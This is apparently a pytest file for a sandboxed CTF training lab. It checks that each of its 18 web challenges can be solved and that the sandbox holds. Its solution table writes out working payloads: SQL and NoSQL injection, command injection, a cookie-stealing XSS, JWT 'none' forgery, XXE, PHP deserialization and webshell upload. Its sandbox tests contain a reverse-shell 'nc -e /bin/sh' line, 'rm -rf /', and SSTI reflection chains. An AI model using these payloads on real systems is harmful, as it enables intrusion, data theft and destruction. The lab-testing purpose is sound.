"""真 CTF 靶场测试。

三件事必须守住：
1. 每一关都有可复现的标准解法，能真拿到 flag（否则关卡就是死关）。
2. 沙箱逃不出去：虚拟文件系统碰不到真实磁盘、玩具 shell 不起进程、
   模板求值拿不到 Python 反射链、SSRF 不发真实连接。
3. flag 判分严格，答错不泄露答案。
"""

import base64
import json
import os
import sys
from urllib.parse import quote

os.environ["DB_DIR"] = "/tmp/ctf-lab-test"
os.environ["DB_NAME"] = "test.db"
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
os.makedirs("/tmp/ctf-lab-test", exist_ok=True)

import pytest  # noqa: E402

from app.ctf import dispatch, get_hints, list_challenges, reset, submit_flag  # noqa: E402
from app.ctf.challenges import CHALLENGES, get_challenge, reset_labs  # noqa: E402


@pytest.fixture(autouse=True)
def _clean_labs():
    reset_labs()
    yield
    reset_labs()


def _b64u(text: str) -> str:
    import base64

    return base64.urlsafe_b64encode(text.encode()).rstrip(b"=").decode()


NONE_TOKEN = (
    _b64u('{"alg":"none","typ":"JWT"}') + "." + _b64u('{"user":"guest","role":"admin"}') + "."
)

MULTIPART = (
    "------lab\r\n"
    'Content-Disposition: form-data; name="file"; filename="shell.phtml"\r\n'
    "Content-Type: image/png\r\n\r\n"
    "PNG\r\n"
    "------lab--\r\n"
)

# 反序列化关的标准 payload：Diag 是带危险魔术方法的类，cmd 走玩具 shell
OBJ_PAYLOAD = 'O:4:"Diag":1:{s:3:"cmd";s:19:"cat secret/flag.txt";}'
OBJ_COOKIE = base64.b64encode(OBJ_PAYLOAD.encode()).decode()

ADMIN_RESET_TOKEN = base64.b64encode(b"admin:lab-2026").decode()

# (关卡 id, method, path, headers, body, 是否需要二次请求)
SOLUTIONS = [
    (
        "sqli-login",
        "POST",
        "/login",
        {"Content-Type": "application/x-www-form-urlencoded"},
        "username=' OR '1'='1' -- &password=",
        False,
    ),
    (
        "sqli-union",
        "GET",
        "/product?id=-1 UNION SELECT id,name,value FROM secrets",
        {},
        "",
        False,
    ),
    ("idor-order", "GET", "/api/orders/1004", {"X-User-Id": "1001"}, "", False),
    ("path-traversal", "GET", "/download?file=../../secret/flag.txt", {}, "", False),
    (
        "cmd-injection",
        "POST",
        "/tools/ping",
        {"Content-Type": "application/x-www-form-urlencoded"},
        "ip=127.0.0.1;cat secret/flag.txt",
        False,
    ),
    (
        "xss-reflect",
        "GET",
        "/report?url=" + quote('<img src=x onerror="fetch(\'/collect?c=\'+document.cookie)">'),
        {},
        "",
        False,
    ),
    ("ssti-template", "GET", "/greet?name=" + quote("{{flag}}"), {}, "", False),
    (
        "weak-password",
        "POST",
        "/admin/login",
        {"Content-Type": "application/x-www-form-urlencoded"},
        "username=admin&password=P%40ssw0rd",
        False,
    ),
    ("source-leak", "GET", "/backup.zip", {}, "", False),
    ("jwt-none", "GET", "/admin", {"Authorization": "Bearer " + NONE_TOKEN}, "", False),
    (
        "ssrf-internal",
        "GET",
        "/fetch?url=http://127.0.0.1:8080/internal/flag",
        {},
        "",
        False,
    ),
    (
        "logic-price",
        "POST",
        "/checkout",
        {"Content-Type": "application/x-www-form-urlencoded"},
        "item=x&price=-100&qty=1",
        False,
    ),
    (
        "upload-bypass",
        "POST",
        "/upload",
        {"Content-Type": "multipart/form-data; boundary=----lab"},
        MULTIPART,
        True,
    ),
    (
        "xxe-import",
        "POST",
        "/import",
        {"Content-Type": "application/xml"},
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY xxe SYSTEM '
        '"file:///secret/flag.txt">]><data><user>&xxe;</user></data>',
        False,
    ),
    (
        "php-object-inject",
        "GET",
        "/preferences",
        {"Cookie": "profile=" + OBJ_COOKIE},
        "",
        False,
    ),
    (
        "nosql-inject",
        "POST",
        "/api/v2/login",
        {"Content-Type": "application/json"},
        '{"username":{"$ne":null},"password":{"$ne":null}}',
        False,
    ),
    (
        "mass-assignment",
        "PATCH",
        "/api/users/me",
        {"Content-Type": "application/json"},
        '{"nickname":"小林","role":"admin"}',
        False,
    ),
    (
        "reset-token",
        "POST",
        "/reset-password",
        {"Content-Type": "application/x-www-form-urlencoded"},
        "token=" + ADMIN_RESET_TOKEN + "&new_password=hacked123",
        False,
    ),
]


# ---------------------------------------------------------------- 关卡元数据


def test_challenge_count_and_unique_ids():
    ids = [c.id for c in CHALLENGES]
    assert len(ids) == 18
    assert len(set(ids)) == 18


def test_every_challenge_has_teaching_fields():
    for c in CHALLENGES:
        assert c.title and c.brief and c.objective and c.lesson
        assert len(c.hints) >= 3, c.id
        assert c.starter.get("path"), c.id
        assert c.difficulty in {"入门", "进阶", "高级"}, c.id


def test_public_view_hides_flag():
    for item in list_challenges():
        assert "flag" not in item
        assert "lesson" not in item
        assert item["flag_prefix"] == "FLAG{"


def test_solution_table_covers_every_challenge():
    covered = {row[0] for row in SOLUTIONS}
    assert covered == {c.id for c in CHALLENGES}


# ---------------------------------------------------------------- 每关都能打通


@pytest.mark.parametrize("cid,method,path,headers,body,second", SOLUTIONS)
def test_level_is_solvable(cid, method, path, headers, body, second):
    challenge = get_challenge(cid)
    response = dispatch(cid, method=method, path=path, headers=headers, body=body)
    if second and challenge.flag not in response.body:
        response = dispatch(cid, method="GET", path="/uploads/shell.phtml")
    assert challenge.flag in response.body, f"{cid} 标准解法没拿到 flag：{response.body[:200]}"


@pytest.mark.parametrize("cid,method,path,headers,body,second", SOLUTIONS)
def test_starting_request_is_harmless(cid, method, path, headers, body, second):
    """每关给的起始请求本身不应该直接带出 flag（否则等于送答案）。"""
    challenge = get_challenge(cid)
    starter = challenge.starter
    response = dispatch(
        cid,
        method=starter.get("method", "GET"),
        path=starter.get("path", "/"),
        headers=starter.get("headers", {}),
        body=starter.get("body", ""),
    )
    assert challenge.flag not in response.body, f"{cid} 的起始请求就泄露了答案"


# ---------------------------------------------------------------- flag 判分


def test_submit_flag_correct_and_wrong():
    challenge = get_challenge("idor-order")
    assert submit_flag("idor-order", challenge.flag)["correct"] is True
    assert submit_flag("idor-order", " FLAG{wrong} ")["correct"] is False
    wrong = submit_flag("idor-order", "FLAG{wrong}")
    assert wrong["flag"] == ""  # 答错不回显答案
    assert submit_flag("idor-order", challenge.flag)["flag"] == challenge.flag


def test_submit_flag_unknown_challenge():
    from app.ctf.engine import CtfError

    with pytest.raises(CtfError):
        submit_flag("no-such-level", "FLAG{x}")


def test_hints_are_graded():
    first = get_hints("sqli-login", 1)
    assert len(first["hints"]) == 1 and first["has_more"] is True
    full = get_hints("sqli-login", 99)
    assert len(full["hints"]) == get_challenge("sqli-login").hints.__len__()
    assert full["has_more"] is False
    assert get_hints("sqli-login", 0)["hints"] == []


# ---------------------------------------------------------------- 沙箱不可逃逸


def test_path_traversal_cannot_read_real_disk(tmp_path):
    sentinel = tmp_path / "ctf_sentinel.txt"
    sentinel.write_text("REAL_DISK_SENTINEL_VALUE_9f3a", encoding="utf-8")
    real = str(sentinel).replace("\\", "/")

    attempts = [
        real,
        "../" * 12 + real.lstrip("/"),
        quote(real),
        "....//" * 6 + "etc/hosts",
        "/etc/shadow",
    ]
    for attempt in attempts:
        response = dispatch(
            "path-traversal", method="GET", path="/download?file=" + quote(attempt)
        )
        assert "REAL_DISK_SENTINEL_VALUE_9f3a" not in response.body, attempt


def test_traversal_only_serves_virtual_files():
    """穿越到 etc/passwd 拿到的是关卡预置的假文件，不是真实 /etc/passwd。"""
    response = dispatch(
        "path-traversal", method="GET", path="/download?file=../../etc/passwd"
    )
    assert "www-data" in response.body
    assert "root:x:0:0:root:/root:/bin/bash" in response.body


def test_command_injection_never_reads_real_disk(tmp_path):
    sentinel = tmp_path / "cmd_sentinel.txt"
    sentinel.write_text("CMD_SENTINEL_4b7c", encoding="utf-8")
    real = str(sentinel).replace("\\", "/")
    response = dispatch(
        "cmd-injection",
        method="POST",
        path="/tools/ping",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="ip=1.1.1.1;cat " + quote(real),
    )
    assert "CMD_SENTINEL_4b7c" not in response.body


def test_command_injection_blocks_dangerous_binaries():
    response = dispatch(
        "cmd-injection",
        method="POST",
        path="/tools/ping",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="ip=1.1.1.1;rm -rf /;nc -e /bin/sh 1.2.3.4 4444",
    )
    assert "command not found" in response.body


def test_ssti_blocks_reflection_chain():
    for expr in (
        "{{__import__('os').popen('id').read()}}",
        "{{''.__class__.__mro__}}",
        "{{self.__init__.__globals__}}",
    ):
        response = dispatch(
            "ssti-template", method="GET", path="/greet?name=" + quote(expr)
        )
        assert "unsafe expression" in response.body, expr
        # 报错文本本身不能把表达式求值结果带出来
        assert "uid=" not in response.body


def test_ssti_without_builtins_cannot_open_files():
    response = dispatch(
        "ssti-template", method="GET", path="/greet?name=" + quote('{{open("/etc/passwd").read()}}')
    )
    assert "root:x:0:0" not in response.body


def test_no_real_network_during_any_level(monkeypatch):
    """所有关卡跑一遍，期间任何 socket 连接都算失败。"""
    import socket

    def _boom(*args, **kwargs):
        raise AssertionError("靶场发起了真实网络连接")

    monkeypatch.setattr(socket, "socket", _boom)
    monkeypatch.setattr(socket, "create_connection", _boom)

    for cid, method, path, headers, body, second in SOLUTIONS:
        dispatch(cid, method=method, path=path, headers=headers, body=body)
        if second:
            dispatch(cid, method="GET", path="/uploads/shell.phtml")


def test_ssrf_only_reaches_virtual_internal():
    external = dispatch(
        "ssrf-internal",
        method="GET",
        path="/fetch?url=http://169.254.169.254/latest/meta-data/",
    )
    assert external.status == 502
    assert "ami-id" not in external.body

    internal = dispatch(
        "ssrf-internal", method="GET", path="/fetch?url=http://127.0.0.1:8080/"
    )
    assert "内网运维面板" in internal.body


# ---------------------------------------------------------------- 反序列化关


def _diag_cookie(cmd: str) -> dict:
    payload = f'O:4:"Diag":1:{{s:3:"cmd";s:{len(cmd)}:"{cmd}";}}'
    return {"Cookie": "profile=" + base64.b64encode(payload.encode()).decode()}


def test_deserialization_requires_base64_cookie():
    """直接把明文 payload 塞进 Cookie 应该被拒，逼玩家真的做一次编码。"""
    response = dispatch(
        "php-object-inject",
        method="GET",
        path="/preferences",
        headers={"Cookie": "profile=" + OBJ_PAYLOAD},
    )
    assert response.status == 400
    assert get_challenge("php-object-inject").flag not in response.body


def test_deserialization_reports_string_length_mismatch():
    """s:N 里的 N 写错要给出可读报错——这是该关的教学点之一。"""
    payload = 'O:4:"Diag":1:{s:3:"cmd";s:5:"whoami";}'
    response = dispatch(
        "php-object-inject",
        method="GET",
        path="/preferences",
        headers={"Cookie": "profile=" + base64.b64encode(payload.encode()).decode()},
    )
    assert response.status == 400
    assert "长度" in response.body


def test_deserialization_source_leak_does_not_contain_flag():
    response = dispatch("php-object-inject", method="GET", path="/src/Profile.php")
    assert response.status == 200
    assert "Diag" in response.body and "__wakeup" in response.body
    assert get_challenge("php-object-inject").flag not in response.body


def test_deserialization_gadget_stays_inside_sandbox():
    """gadget 里写危险命令只能是「command not found」，不能真执行。"""
    for cmd in ("rm -rf /", "nc -e /bin/sh 1.2.3.4 4444"):
        response = dispatch(
            "php-object-inject", method="GET", path="/preferences", headers=_diag_cookie(cmd)
        )
        assert "command not found" in response.body, cmd


def test_deserialization_unknown_class_errors_out():
    payload = 'O:7:"Unknown":0:{}'
    response = dispatch(
        "php-object-inject",
        method="GET",
        path="/preferences",
        headers={"Cookie": "profile=" + base64.b64encode(payload.encode()).decode()},
    )
    assert response.status == 500
    assert "找不到类" in response.body


# ---------------------------------------------------------------- NoSQL 注入关


def test_nosql_string_credentials_still_rejected():
    response = dispatch(
        "nosql-inject",
        method="POST",
        path="/api/v2/login",
        headers={"Content-Type": "application/json"},
        body='{"username":"admin","password":"wrong-password"}',
    )
    assert response.status == 401
    assert get_challenge("nosql-inject").flag not in response.body


def test_nosql_regex_operator_also_bypasses():
    response = dispatch(
        "nosql-inject",
        method="POST",
        path="/api/v2/login",
        headers={"Content-Type": "application/json"},
        body='{"username":"admin","password":{"$regex":".*"}}',
    )
    assert response.status == 200
    assert get_challenge("nosql-inject").flag in response.body


def test_nosql_rejects_non_json_body():
    response = dispatch(
        "nosql-inject",
        method="POST",
        path="/api/v2/login",
        headers={"Content-Type": "application/json"},
        body="username=admin&password=x",
    )
    assert response.status == 400


# ---------------------------------------------------------------- 批量赋值关


def test_mass_assignment_keeps_identity_fields():
    response = dispatch(
        "mass-assignment",
        method="PATCH",
        path="/api/users/me",
        headers={"Content-Type": "application/json"},
        body='{"id":999,"username":"root","nickname":"x","role":"admin"}',
    )
    user = json.loads(response.body)["user"]
    assert user["id"] == 1001
    assert user["username"] == "lin"
    assert user["role"] == "admin"


def test_mass_assignment_without_role_does_not_leak():
    response = dispatch(
        "mass-assignment",
        method="PATCH",
        path="/api/users/me",
        headers={"Content-Type": "application/json"},
        body='{"nickname":"小明"}',
    )
    assert "admin_console_note" not in response.body


# ---------------------------------------------------------------- 重置令牌关


def test_reset_token_cannot_be_requested_for_admin():
    response = dispatch("reset-token", method="GET", path="/forgot-password?user=admin")
    assert response.status == 403
    assert get_challenge("reset-token").flag not in response.body


def test_reset_token_rejects_garbage():
    response = dispatch(
        "reset-token",
        method="POST",
        path="/reset-password",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body="token=YWJj&new_password=hacked123",
    )
    assert response.status == 403


def test_reset_token_for_other_user_does_not_leak():
    token = base64.b64encode(b"alice:lab-2026").decode()
    response = dispatch(
        "reset-token",
        method="POST",
        path="/reset-password",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=f"token={token}&new_password=hacked123",
    )
    assert response.status == 200
    assert get_challenge("reset-token").flag not in response.body


def test_reset_token_is_predictable_by_design():
    """这一关的漏洞就是「令牌可预测」，测试直接把规律钉住。"""
    from app.ctf.handlers_misc import _token_for, _user_from_token

    assert _token_for("alice") != _token_for("admin")
    assert _user_from_token(_token_for("admin")) == "admin"
    assert base64.b64decode(ADMIN_RESET_TOKEN).decode() == "admin:lab-2026"


# ---------------------------------------------------------------- 状态与边界


def test_upload_state_persists_across_requests():
    challenge = get_challenge("upload-bypass")
    upload = dispatch(
        "upload-bypass",
        method="POST",
        path="/upload",
        headers={"Content-Type": "multipart/form-data; boundary=----lab"},
        body=MULTIPART,
    )
    assert upload.status == 200
    fetched = dispatch("upload-bypass", method="GET", path="/uploads/shell.phtml")
    assert challenge.flag in fetched.body


def test_upload_blocks_php_extension():
    body = MULTIPART.replace("shell.phtml", "shell.php")
    response = dispatch(
        "upload-bypass",
        method="POST",
        path="/upload",
        headers={"Content-Type": "multipart/form-data; boundary=----lab"},
        body=body,
    )
    assert response.status == 403


def test_upload_blocks_non_image_content_type():
    body = MULTIPART.replace("image/png", "application/x-php")
    response = dispatch(
        "upload-bypass",
        method="POST",
        path="/upload",
        headers={"Content-Type": "multipart/form-data; boundary=----lab"},
        body=body,
    )
    assert response.status == 403


def test_reset_clears_upload_state():
    dispatch(
        "upload-bypass",
        method="POST",
        path="/upload",
        headers={"Content-Type": "multipart/form-data; boundary=----lab"},
        body=MULTIPART,
    )
    reset("upload-bypass")
    assert dispatch("upload-bypass", method="GET", path="/uploads/shell.phtml").status == 404


def test_oversized_body_rejected():
    from app.ctf.engine import MAX_BODY, CtfError

    with pytest.raises(CtfError):
        dispatch("xxe-import", method="POST", path="/import", body="x" * (MAX_BODY + 1))


def test_unknown_level_raises():
    from app.ctf.engine import CtfError

    with pytest.raises(CtfError):
        dispatch("no-such-level", method="GET", path="/")


def test_unknown_path_returns_404():
    response = dispatch("idor-order", method="GET", path="/nothing-here")
    assert response.status == 404


# ---------------------------------------------------------------- API


def _client():
    from fastapi.testclient import TestClient

    import main

    main.init_db()
    return TestClient(main.app)


def _auth_headers(client) -> dict:
    creds = {"username": "ctfplayer", "password": "ctfpass123"}
    resp = client.post("/api/login", json=creds)
    if resp.status_code != 200:
        client.post(
            "/api/register",
            json={**creds, "email": "ctfplayer@example.com"},
        )
        resp = client.post("/api/login", json=creds)
    assert resp.status_code == 200, resp.text
    return {"Authorization": "Bearer " + resp.json()["token"]}


def test_api_requires_login():
    client = _client()
    assert client.get("/api/ctf/challenges").status_code in (401, 403)


def test_api_challenges_and_send():
    client = _client()
    headers = _auth_headers(client)

    listing = client.get("/api/ctf/challenges", headers=headers)
    assert listing.status_code == 200
    body = listing.json()["data"]
    assert len(body["challenges"]) == 18
    assert body["stats"]["total"] == 18

    sent = client.post(
        "/api/ctf/send",
        headers=headers,
        json={
            "challenge_id": "idor-order",
            "method": "GET",
            "path": "/api/orders/1004",
            "headers": {"X-User-Id": "1001"},
            "body": "",
        },
    )
    assert sent.status_code == 200
    data = sent.json()["data"]
    assert data["status"] == 200
    assert get_challenge("idor-order").flag in data["body"]
    assert data["flags"] == [get_challenge("idor-order").flag]


def test_api_submit_and_progress():
    client = _client()
    headers = _auth_headers(client)
    flag = get_challenge("logic-price").flag

    wrong = client.post(
        "/api/ctf/submit",
        headers=headers,
        json={"challenge_id": "logic-price", "flag": "FLAG{nope}"},
    )
    assert wrong.status_code == 200
    assert wrong.json()["data"]["correct"] is False

    right = client.post(
        "/api/ctf/submit",
        headers=headers,
        json={"challenge_id": "logic-price", "flag": flag},
    )
    assert right.status_code == 200
    assert right.json()["data"]["correct"] is True

    progress = client.get("/api/ctf/progress", headers=headers)
    assert progress.status_code == 200
    data = progress.json()["data"]
    assert "logic-price" in data["solved"]
    assert data["total"] == 18


def test_api_hints_endpoint():
    client = _client()
    headers = _auth_headers(client)
    resp = client.get(
        "/api/ctf/hints", headers=headers, params={"challenge_id": "ssrf-internal", "level": 2}
    )
    assert resp.status_code == 200
    data = resp.json()["data"]
    assert len(data["hints"]) == 2
    assert data["has_more"] is True


def test_api_send_rejects_oversized_body():
    client = _client()
    headers = _auth_headers(client)
    resp = client.post(
        "/api/ctf/send",
        headers=headers,
        json={"challenge_id": "xxe-import", "method": "POST", "path": "/import", "body": "x" * 70000},
    )
    assert resp.status_code == 400


def test_api_unknown_challenge_404():
    client = _client()
    headers = _auth_headers(client)
    resp = client.post(
        "/api/ctf/send",
        headers=headers,
        json={"challenge_id": "nope", "method": "GET", "path": "/"},
    )
    assert resp.status_code == 404


def test_ctf_endpoints_have_their_own_rate_limit():
    """靶场是高频试 payload 的场景，不能被 /api/ 的通用配额卡到 429。"""
    from app.core.rate_limiter import RateLimiter

    limiter = RateLimiter()
    for path in ("/api/ctf/send", "/api/ctf/submit", "/api/ctf/hints"):
        rule = limiter.get_rule(path)
        assert rule is not None
        assert rule.path_prefix == "/api/ctf/"
        assert rule.requests_per_minute >= 120
        assert rule.burst >= 30


def test_ctf_rate_limit_allows_a_solving_session():
    """连续打 18 关（每关至少 2 个请求）不该被限流。"""
    import asyncio

    from app.core.rate_limiter import RateLimiter

    limiter = RateLimiter()
    for _ in range(60):
        allowed, _headers = asyncio.run(limiter.check("/api/ctf/send", "127.0.0.1"))
        assert allowed, "靶场请求被限流拦截"


# ---------------------------------------------------------------- 真实 HTTP 挂载


def test_lab_mount_requires_login():
    """靶场挂到真实路径后仍是登录可见，不能被匿名打。"""
    client = _client()
    assert client.get("/lab/sqli-login/").status_code in (401, 403)


def test_lab_mount_renders_a_form_for_post_only_endpoints():
    """只收 POST 的接口，GET 时要给出能填的表单，而不是 404。"""
    client = _client()
    headers = _auth_headers(client)
    resp = client.get("/lab/sqli-login/login", headers=headers)
    assert resp.status_code == 200
    assert "<form" in resp.text
    assert 'name="username"' in resp.text


def test_lab_mount_home_shows_site_entries():
    """根路径要渲染站点首页，爬虫才能顺着链接往下走。"""
    client = _client()
    headers = _auth_headers(client)
    resp = client.get("/lab/sqli-union/", headers=headers)
    assert resp.status_code == 200
    assert "商品中心" in resp.text
    assert "/product?id=1" in resp.text


def test_lab_mount_reaches_handler_and_returns_raw_response():
    """挂载端点必须原样返回 handler 的响应，不套 API 信封。"""
    client = _client()
    headers = _auth_headers(client)
    resp = client.post(
        "/lab/sqli-login/login",
        headers={**headers, "content-type": "application/x-www-form-urlencoded"},
        content="username=admin' -- &password=x",
    )
    assert resp.status_code == 200
    assert "FLAG{sqli_login_2026}" in resp.text
    assert '"code"' not in resp.text  # 没有 {code,data,meta} 包装


def test_lab_mount_supports_options_without_auth_leak():
    """工具会先探 OPTIONS，得给出 Allow，而不是 404。"""
    client = _client()
    headers = _auth_headers(client)
    resp = client.options("/lab/cmd-injection/tools/ping", headers=headers)
    assert resp.status_code in (200, 204)
    assert "POST" in resp.headers.get("allow", "")


def test_every_challenge_has_a_reachable_entry():
    """每一关的入口页都必须能打开。

    这条守的是"扫描器爬得进去"：只要有一关根路径还是 404，任何自动化工具
    在第一跳就放弃了，那一关的漏洞永远不可能被发现。
    """
    client = _client()
    headers = _auth_headers(client)
    for challenge in CHALLENGES:
        resp = client.get(f"/lab/{challenge.id}/", headers=headers)
        assert resp.status_code == 200, f"{challenge.id} 入口页打不开"
        assert "404" not in resp.text[:80], f"{challenge.id} 入口页还是 404"


def test_lab_rate_limit_is_registered():
    """/lab/ 与 /api/ctf/ 同一条配额，否则扫描器整轮跑会被 429 掐断。"""
    from app.core.rate_limiter import RateLimiter

    limiter = RateLimiter()
    rule = limiter.get_rule("/lab/sqli-login/login")
    assert rule is not None
    assert rule.requests_per_minute >= 120


def test_injection_detectors_pass_auth_headers_through():
    """注入检测必须带上认证头，否则需要登录的接口一律 401，等于没测。"""
    import inspect

    from app.plugins.detectors.src_adapter import ReflectedXSSDetector, SQLiDetector
    from src_scanner import detect_sqli_src, detect_xss_src

    for fn in (detect_sqli_src, detect_xss_src):
        assert "headers" in inspect.signature(fn).parameters, fn.__name__
    for cls in (SQLiDetector, ReflectedXSSDetector):
        source = inspect.getsource(cls.detect)
        assert "context.headers" in source, f"{cls.name} 没有透传认证头"


def test_lab_accepts_cookie_and_query_token():
    """浏览器地址栏打开 /lab/ 带不了 Authorization 头，得认 Cookie 和 query 令牌。

    这是「打开」按钮能用的前提：只认 Bearer 的话，新窗口永远是 401。
    """
    client = _client()
    headers = _auth_headers(client)
    token = headers["Authorization"].split(" ", 1)[1]

    resp = client.get(f"/lab/sqli-login/login?lab_token={token}")
    assert resp.status_code == 200
    # 从地址栏进来顺手种 Cookie，页面内跳转才不掉登录态
    assert "vs_token" in (resp.headers.get("set-cookie") or "")

    resp = client.get("/lab/sqli-login/", cookies={"vs_token": token})
    assert resp.status_code == 200


def test_lab_rejects_bad_tokens():
    client = _client()
    assert client.get("/lab/sqli-login/?lab_token=not-a-token").status_code == 401
    assert client.get("/lab/sqli-login/", cookies={"vs_token": "nope"}).status_code == 401
